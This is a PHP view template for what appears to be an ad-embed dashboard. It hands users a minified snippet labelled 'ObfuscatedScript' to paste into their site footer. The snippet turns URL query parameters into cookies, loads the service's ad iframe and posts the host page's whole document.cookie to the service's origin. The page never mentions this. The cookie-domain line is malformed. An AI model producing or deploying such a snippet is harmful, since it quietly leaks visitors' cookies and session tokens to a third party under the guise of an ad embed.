<link rel="stylesheet" href="https://code.jquery.com/ui/1.13.3/themes/base/jquery-ui.css">
<style>
  .custom-btn {
    margin: 5px;
  }

  .attachment-block {
    border: 1px solid #ddd;
    padding: 10px;
    border-radius: 5px;
    background: #f9f9f9;
    margin-bottom: 10px;
  }

  .attachment-text {
    font-size: 14px;
    color: #333;
  }

  .username small {
    font-weight: bold;
    color: #555;
  }

  .card-title a {
    text-decoration: none;
    color: #007bff;
  }

  .iframe-container {
    min-height: 600px;
    border: 1px solid #ddd;
    border-radius: 5px;
    overflow: hidden;
  }

  pre {
    background: #f5f5f5;
    padding: 15px;
    border-radius: 5px;
    white-space: pre-wrap;
    word-wrap: break-word;
  }

  strong {
    font-size: 16px;
    color: #007bff;
  }
</style>

<div class="content-wrapper">
  <section class="content">

    <div class="container-fluid">
      <div class="row mb-0 align-items-center">
        <div class="col-sm-6">
          <h5 class="pt-3 pb-3 text-dark mb-0"><?= $title ?> </h5>
        </div><!-- /.col -->
      </div>
    </div>
    <div class="card card-default color-palette-bo">

      <?php
      $title = $script['name'];
      $display_id = $script['display_id'];
      $domain = "https://google.com";
      ?>
      <div class="card-body">
        <div class="row">
          <div class="col-md-6">
            <div class="box-body">
              <strong>Congratulations!</strong> Here is the script. Please follow the instructions below:
              <pre>
            <strong>Add this container anywhere in your page:</strong>
            &lt;div id="iframeContainer"&gt;&lt;/div&gt;
            <strong>Add this script in the footer of the page:</strong>
            &lt;script id="ObfuscatedScript" type="text/javascript"&gt;
            (function(){var e=Object.fromEntries(new URLSearchParams(window.location.search)),t=function(e,t,n){var o=new Date;o.setTime(o.getTime()+60*n*60*1e3),document.cookie=e+"="+t+"; expires="+o.toUTCString()+"; path=/; domain=.<?= $domain ?>; SameSite=None; Secure"};Object.entries(e).forEach(e=>t(e[0],e[1],1))})();var setupIframe=()=>{var e=document.createElement("iframe");Object.assign(e,{src:"<?= base_url('ads/' . $display_id); ?>",title:"<?= $title; ?>",width:"100%",height:"600",frameBorder:"0",allowFullscreen:!0}),e.onload=()=>{e.contentWindow.postMessage(document.cookie,"<?= base_url() ?>")},document.getElementById("iframeContainer").appendChild(e)};window.onload=setupIframe;
            &lt;/script&gt;
            <strong>UUID posting URL:<?= base_url('api/') . '&lt;UUID&gt;'; ?></strong>
            </pre>
            </div>
          </div>
          <div class="col-md-6">
            <div class="iframe-container">
              <iframe src="<?= base_url('ads/' . $display_id); ?>" title="<?= $title; ?>" width="100%"
                height="600"></iframe>
            </div>
          </div>
        </div>
      </div>
    </div>
  </section>
</div>